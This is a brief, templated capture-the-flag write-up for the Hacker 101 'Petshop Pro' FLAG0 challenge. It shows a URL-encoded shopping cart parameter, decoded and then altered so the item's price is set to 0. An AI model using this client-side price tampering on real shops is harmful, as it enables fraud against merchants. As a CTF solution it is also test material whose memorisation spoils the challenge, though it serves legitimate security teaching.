# Petshop Pro - FLAG0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BABAB613178C0CB9`
> Repository: testert1ng/hacker101-ctf
> Original path: petshop_pro/flag0/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/petshop_pro/flag0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

Public hacker 101 ctf write-up for Petshop Pro - FLAG0.

## Concept

Public hacker 101 ctf write-up for Petshop Pro - FLAG0.

## Objective

Reproduce the documented solution for Petshop Pro - FLAG0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x01 Shopping Cart
- 0x01 Shopping Cart (command 2)
- 0x02 Change Price to 0

## Tools

burpsuite

## Phases

### analysis: 0x01 Shopping Cart

Decoded

Documented artifact:
cart=%5B%5B1%2C+%7B%22logo%22%3A+%22puppy.jpg%22%2C+%22price%22%3A+7.95%2C+%22name%22%3A+%22Puppy%22%2C+%22desc%22%3A+%228%5C%22x10%5C%22+color+glossy+photograph+of+a+puppy.%22%7D%5D%5D

### analysis: 0x01 Shopping Cart (command 2)

Decoded

Documented artifact:
cart=[[1, {"logo": "puppy.jpg", "price": 7.95, "name": "Puppy", "desc": "8\"x10\" color glossy photograph of a puppy."}]]

### analysis: 0x02 Change Price to 0

Perform the documented 0x02 Change Price to 0 step.

Documented artifact:
cart=%5B%5B1%2C+%7B%22logo%22%3A+%22puppy.jpg%22%2C+%22price%22%3A+0%2C+%22name%22%3A+%22Puppy%22%2C+%22desc%22%3A+%228%5C%22x10%5C%22+color+glossy+photograph+of+a+puppy.%22%7D%5D%5D

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `petshop_pro/flag0/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/petshop_pro/flag0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
